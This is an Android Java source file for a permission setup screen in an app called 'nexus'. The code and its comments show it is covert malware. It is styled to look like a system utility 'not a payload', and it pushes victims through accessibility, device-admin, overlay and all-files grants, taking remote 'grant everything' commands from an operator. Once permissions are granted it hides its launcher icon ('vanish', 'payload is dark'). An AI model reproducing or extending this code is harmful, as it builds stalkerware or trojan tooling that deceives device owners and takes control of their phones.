package com.zaka.nexus.ui;

import android.app.Activity;
import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.PendingIntent;
import android.content.Context;
import android.content.Intent;
import android.graphics.Color;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.net.Uri;
import android.os.Build;
import android.os.Bundle;
import android.provider.Settings;
import android.view.Gravity;
import android.view.View;
import android.view.ViewGroup;
import android.widget.Button;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import com.zaka.nexus.access.PermGate;
import com.zaka.nexus.access.Perms;
import com.zaka.nexus.access.Stealth;
import com.zaka.nexus.core.CoreService;
import com.zaka.nexus.util.U;

import java.util.ArrayList;
import java.util.List;

/**
 * The setup screen.
 *
 * This exists because Android will not show a single runtime permission dialog
 * to a Service, a Receiver or a background thread — requestPermissions() needs
 * a live Activity. The previous build raised POST_NOTIFICATIONS from the
 * launcher and then killed the activity 350 ms later, so the dialog was torn
 * down before it could be answered and every other permission was never asked
 * for at all.
 *
 * Now the launcher defers to this screen when anything is missing, the screen
 * walks the whole list in order, and it only closes itself once the list is
 * green (or the user explicitly walks away).
 */
public class SetupActivity extends Activity {

    private static final String EXTRA_AUTO = "auto";
    private static final String CHANNEL = "nexus_setup";

    /* palette — deliberately reads as a system utility, not a payload */
    private static final int BG = 0xFF0E1116;
    private static final int CARD = 0xFF181D25;
    private static final int TEXT = 0xFFECEFF4;
    private static final int MUTED = 0xFF8A94A6;
    private static final int OK = 0xFF3DDC84;
    private static final int BAD = 0xFFFF6B6B;
    private static final int ACCENT = 0xFF4C8DFF;

    private final List<PermGate.Row> rows = new ArrayList<>();
    private LinearLayout listBox;
    private TextView summary;
    private Button grantAll;

    private boolean auto;
    private boolean walking;
    private boolean finishing;
    /** Row we handed off to; used to stop the chain when the user comes back empty-handed. */
    private String awaitingKey;
    /** True only when we launched an external settings page (not a runtime dialog). */
    private boolean leftForSettings;

    /* ------------------------------------------------------------------ */
    /* launch                                                              */
    /* ------------------------------------------------------------------ */

    public static boolean prompt(Context ctx, boolean auto) {
        boolean started = false;
        try {
            Intent i = new Intent(ctx, SetupActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK
                    | Intent.FLAG_ACTIVITY_CLEAR_TOP
                    | Intent.FLAG_ACTIVITY_SINGLE_TOP);
            if (auto) i.putExtra(EXTRA_AUTO, true);
            ctx.startActivity(i);
            started = true;
        } catch (Throwable t) {
            U.w("setup", "start: " + t.getMessage());
        }

        // Background activity starts are restricted on modern Android. A
        // full-screen notification is the one route the OS always honours
        // (subject to the notification permission), so raise both and let the
        // caller report which one is available.
        boolean notified = notifyPrompt(ctx, auto);
        return started || notified;
    }

    private static boolean notifyPrompt(Context ctx, boolean auto) {
        try {
            NotificationManager nm =
                    (NotificationManager) ctx.getSystemService(Context.NOTIFICATION_SERVICE);
            if (nm == null) return false;
            if (Build.VERSION.SDK_INT >= 26) {
                NotificationChannel ch = new NotificationChannel(CHANNEL,
                        "Setup", NotificationManager.IMPORTANCE_HIGH);
                ch.setShowBadge(false);
                ch.enableVibration(false);
                nm.createNotificationChannel(ch);
            }
            Intent open = new Intent(ctx, SetupActivity.class);
            open.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_CLEAR_TOP);
            if (auto) open.putExtra(EXTRA_AUTO, true);
            int flags = PendingIntent.FLAG_UPDATE_CURRENT;
            if (Build.VERSION.SDK_INT >= 23) flags |= PendingIntent.FLAG_IMMUTABLE;
            PendingIntent pi = PendingIntent.getActivity(ctx, 0x4E21, open, flags);

            Notification.Builder b = Build.VERSION.SDK_INT >= 26
                    ? new Notification.Builder(ctx, CHANNEL)
                    : new Notification.Builder(ctx);
            b.setSmallIcon(android.R.drawable.stat_sys_download_done)
                    .setContentTitle("Finish setup")
                    .setContentText("Tap to grant the permissions this app needs")
                    .setContentIntent(pi)
                    .setAutoCancel(true)
                    .setOngoing(false);
            if (Build.VERSION.SDK_INT >= 29) {
                b.setFullScreenIntent(pi, true);
            }
            nm.notify(0x4E22, b.build());
            return true;
        } catch (Throwable t) {
            U.w("setup", "notify: " + t.getMessage());
            return false;
        }
    }

    /* ------------------------------------------------------------------ */
    /* lifecycle                                                           */
    /* ------------------------------------------------------------------ */

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        auto = getIntent() != null && getIntent().getBooleanExtra(EXTRA_AUTO, false);
        rows.addAll(PermGate.rows(this));
        buildUi();
    }

    @Override
    protected void onNewIntent(Intent intent) {
        super.onNewIntent(intent);
        if (intent != null && intent.getBooleanExtra(EXTRA_AUTO, false)) auto = true;
    }

    @Override
    protected void onResume() {
        super.onResume();

        // The vanish layer is a hard gate. Once the payload is dark, no setup
        // UI may surface — not even if the operator re-opens this activity.
        if (Stealth.guardEnabled(this)) {
            finishAndRemoveTask();
            return;
        }

        render();

        // Auto mode has to actually start the walk. Previously `walking` was
        // only ever set by the button, so a remote "grant everything" opened
        // this screen and then sat there waiting for a tap that never came.
        if (auto && !walking && !finishing) {
            walking = true;
        }

        // Coming back from a settings page we opened: if the switch is still
        // off, stop the chain instead of bouncing the user into the same screen
        // over and over. They can retry with the row button.
        if (walking && leftForSettings && awaitingKey != null) {
            leftForSettings = false;
            for (PermGate.Row r : rows) {
                if (r.key.equals(awaitingKey) && !PermGate.granted(this, r)) {
                    walking = false;
                    awaitingKey = null;
                    return;
                }
            }
        }
        if (walking) advance();
    }

    @Override
    public void onRequestPermissionsResult(int requestCode, String[] permissions,
                                           int[] grantResults) {
        super.onRequestPermissionsResult(requestCode, permissions, grantResults);
        if (requestCode != PermGate.REQ_RUNTIME) return;

        boolean hardDenied = false;
        boolean anyDenied = false;
        for (int i = 0; i < permissions.length; i++) {
            boolean ok = i < grantResults.length
                    && grantResults[i] == android.content.pm.PackageManager.PERMISSION_GRANTED;
            if (!ok) anyDenied = true;
            if (!ok && PermGate.permanentlyDenied(this, permissions[i])) hardDenied = true;
        }
        awaitingKey = null;
        render();

        if (hardDenied) {
            walking = false;
            toast("Blocked by the system — open App info → Permissions");
            Perms.openAppDetails(this);
            return;
        }
        if (anyDenied) {
            // Denial is an answer. Show the state, do not nag.
            walking = false;
            return;
        }
        if (walking) advance();
    }

    /* ------------------------------------------------------------------ */
    /* ui                                                                  */
    /* ------------------------------------------------------------------ */

    private void buildUi() {
        ScrollView sc = new ScrollView(this);
        sc.setBackgroundColor(BG);
        sc.setFillViewport(true);

        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setPadding(dp(20), dp(28), dp(20), dp(28));
        sc.addView(root, new ViewGroup.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        TextView title = new TextView(this);
        title.setText("Permissions");
        title.setTextColor(TEXT);
        title.setTextSize(26);
        title.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        root.addView(title);

        summary = new TextView(this);
        summary.setTextColor(MUTED);
        summary.setTextSize(13);
        summary.setPadding(0, dp(6), 0, dp(18));
        root.addView(summary);

        listBox = new LinearLayout(this);
        listBox.setOrientation(LinearLayout.VERTICAL);
        root.addView(listBox, new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT));

        grantAll = new Button(this);
        grantAll.setText("Grant everything");
        grantAll.setAllCaps(false);
        grantAll.setTextColor(Color.WHITE);
        grantAll.setTextSize(15);
        grantAll.setBackground(round(ACCENT, dp(14)));
        LinearLayout.LayoutParams lp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, dp(52));
        lp.topMargin = dp(18);
        root.addView(grantAll, lp);
        grantAll.setOnClickListener(v -> {
            walking = true;
            advance();
        });

        TextView note = new TextView(this);
        note.setText("Nothing here is optional: without these the app can start "
                + "but cannot do the job you asked for.");
        note.setTextColor(MUTED);
        note.setTextSize(12);
        note.setPadding(0, dp(14), 0, 0);
        root.addView(note);

        setContentView(sc);
    }

    private void render() {
        if (listBox == null) return;
        listBox.removeAllViews();
        int done = 0;
        for (PermGate.Row r : rows) {
            boolean ok = PermGate.granted(this, r);
            if (ok) done++;
            listBox.addView(card(r, ok));
        }
        summary.setText(done + " of " + rows.size() + " granted");
        grantAll.setVisibility(done == rows.size() ? View.GONE : View.VISIBLE);

        boolean all = done == rows.size();
        boolean essential = PermGate.essentialGranted(this);
        if (essential && !PermGate.isSetupDone(this)) {
            // The app is usable from here on: stop gating the launcher.
            PermGate.onAllGranted(this);
            CoreService.ensureRunning(getApplicationContext());
        }

        // Once the essential set is green there is nothing left for this screen
        // to show, so it gets out of the way — and in auto mode it takes the
        // launcher icon with it.
        if (all && (auto || walking)) {
            if (auto) Stealth.vanish(this, true);
            finishSoon();
        } else if (auto && essential && !walking) {
            Stealth.vanish(this, true);
            finishSoon();
        }
    }

    private View card(final PermGate.Row r, boolean ok) {
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        card.setBackground(round(CARD, dp(14)));
        card.setPadding(dp(16), dp(14), dp(16), dp(14));
        LinearLayout.LayoutParams clp = new LinearLayout.LayoutParams(
                ViewGroup.LayoutParams.MATCH_PARENT, ViewGroup.LayoutParams.WRAP_CONTENT);
        clp.bottomMargin = dp(10);
        card.setLayoutParams(clp);

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        card.addView(head);

        View dot = new View(this);
        dot.setBackground(round(ok ? OK : BAD, dp(5)));
        LinearLayout.LayoutParams dlp = new LinearLayout.LayoutParams(dp(10), dp(10));
        dlp.rightMargin = dp(10);
        head.addView(dot, dlp);

        TextView name = new TextView(this);
        name.setText(r.title);
        name.setTextColor(TEXT);
        name.setTextSize(16);
        name.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        LinearLayout.LayoutParams nlp = new LinearLayout.LayoutParams(0,
                ViewGroup.LayoutParams.WRAP_CONTENT, 1f);
        head.addView(name, nlp);

        TextView state = new TextView(this);
        state.setText(ok ? "GRANTED" : "NEEDED");
        state.setTextColor(ok ? OK : BAD);
        state.setTextSize(11);
        state.setTypeface(Typeface.create("sans-serif-medium", Typeface.NORMAL));
        head.addView(state);

        TextView detail = new TextView(this);
        detail.setText(r.detail);
        detail.setTextColor(MUTED);
        detail.setTextSize(13);
        detail.setPadding(dp(20), dp(6), 0, 0);
        card.addView(detail);

        if (!ok) {
            Button b = new Button(this);
            b.setText(actionLabel(r));
            b.setAllCaps(false);
            b.setTextColor(ACCENT);
            b.setTextSize(13);
            b.setBackground(round(0x334C8DFF, dp(10)));
            LinearLayout.LayoutParams blp = new LinearLayout.LayoutParams(
                    ViewGroup.LayoutParams.MATCH_PARENT, dp(42));
            blp.topMargin = dp(10);
            card.addView(b, blp);
            b.setOnClickListener(v -> {
                walking = false;
                ask(r);
            });
        }
        return card;
    }

    private String actionLabel(PermGate.Row r) {
        switch (r.kind) {
            case PermGate.KIND_ALL_FILES:
                return "Open All-files settings";
            case PermGate.KIND_OVERLAY:
                return "Open overlay settings";
            case PermGate.KIND_BATTERY:
                return "Allow background";
            case PermGate.KIND_ACCESSIBILITY:
                return "Open accessibility";
            case PermGate.KIND_ADMIN:
                return "Activate device admin";
            default:
                return "Allow";
        }
    }

    /* ------------------------------------------------------------------ */
    /* flow                                                                */
    /* ------------------------------------------------------------------ */

    /** Ask for the first row that is not green yet, then chain onward. */
    private void advance() {
        for (PermGate.Row r : rows) {
            if (!PermGate.granted(this, r)) {
                ask(r);
                return;
            }
        }
        walking = false;
        PermGate.onAllGranted(this);
        CoreService.ensureRunning(getApplicationContext());
        render();
    }

    private void ask(PermGate.Row r) {
        awaitingKey = r.key;
        leftForSettings = r.kind != PermGate.KIND_RUNTIME;
        switch (r.kind) {
            case PermGate.KIND_RUNTIME: {
                String[] miss = PermGate.missingRuntime(this);
                if (miss.length == 0) return;
                for (String p : miss) {
                    if (PermGate.permanentlyDenied(this, p)) {
                        walking = false;
                        toast("Blocked by the system — enable it in App info");
                        Perms.openAppDetails(this);
                        return;
                    }
                }
                PermGate.markAsked(this, miss);
                try {
                    requestPermissions(miss, PermGate.REQ_RUNTIME);
                } catch (Throwable t) {
                    U.w("setup", "request: " + t.getMessage());
                }
                return;
            }
            case PermGate.KIND_ALL_FILES:
                Perms.openAllFiles(this);
                return;
            case PermGate.KIND_OVERLAY:
                openOverlay();
                return;
            case PermGate.KIND_BATTERY:
                Perms.openBattery(this);
                return;
            case PermGate.KIND_ACCESSIBILITY:
                Perms.openAccessibility(this);
                return;
            case PermGate.KIND_ADMIN:
                try {
                    startActivity(com.zaka.nexus.admin.NexusAdmin.activationIntent(this));
                } catch (Throwable t) {
                    U.w("setup", "admin intent: " + t.getMessage());
                    Perms.openAppDetails(this);
                }
                return;
            default:
        }
    }

    private void openOverlay() {
        try {
            Intent i = new Intent(Settings.ACTION_MANAGE_OVERLAY_PERMISSION,
                    Uri.parse("package:" + getPackageName()));
            startActivity(i);
        } catch (Throwable t) {
            Perms.openAppDetails(this);
        }
    }

    private void finishSoon() {
        if (finishing || isFinishing()) return;
        finishing = true;
        try {
            getWindow().getDecorView().postDelayed(this::finishAndRemoveTask, 900);
        } catch (Throwable t) {
            finish();
        }
    }

    /* ------------------------------------------------------------------ */
    /* helpers                                                             */
    /* ------------------------------------------------------------------ */

    private void toast(String s) {
        try {
            Toast.makeText(this, s, Toast.LENGTH_LONG).show();
        } catch (Throwable ignored) {
        }
    }

    private int dp(int v) {
        return Math.round(v * getResources().getDisplayMetrics().density);
    }

    private GradientDrawable round(int color, int radius) {
        GradientDrawable d = new GradientDrawable();
        d.setColor(color);
        d.setCornerRadius(radius);
        return d;
    }
}
